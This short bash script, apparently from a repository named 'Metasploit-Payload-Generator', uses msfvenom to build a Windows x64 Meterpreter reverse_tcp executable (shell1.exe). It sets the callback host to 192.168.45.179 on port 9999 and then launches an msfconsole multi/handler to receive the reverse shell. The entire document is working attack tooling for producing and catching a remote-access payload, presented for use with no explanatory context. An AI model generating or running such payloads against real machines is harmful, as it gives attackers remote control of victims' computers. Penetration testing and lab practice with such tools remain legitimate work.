# Metasploit-Payload-Generator

#!/bin/bash

LHOST=192.168.45.179
LPORT=9999
PAYLOAD=windows/x64/meterpreter/reverse_tcp
FILE=shell1.exe
ARCH=x64

# Generate payload
msfvenom -p $PAYLOAD --platform windows -a $ARCH LHOST=$LHOST LPORT=$LPORT -f exe -o $FILE

# Start handler automatically
msfconsole -q -x "
use exploit/multi/handler;
set payload $PAYLOAD;
set LHOST $LHOST;
set LPORT $LPORT;
run;
"
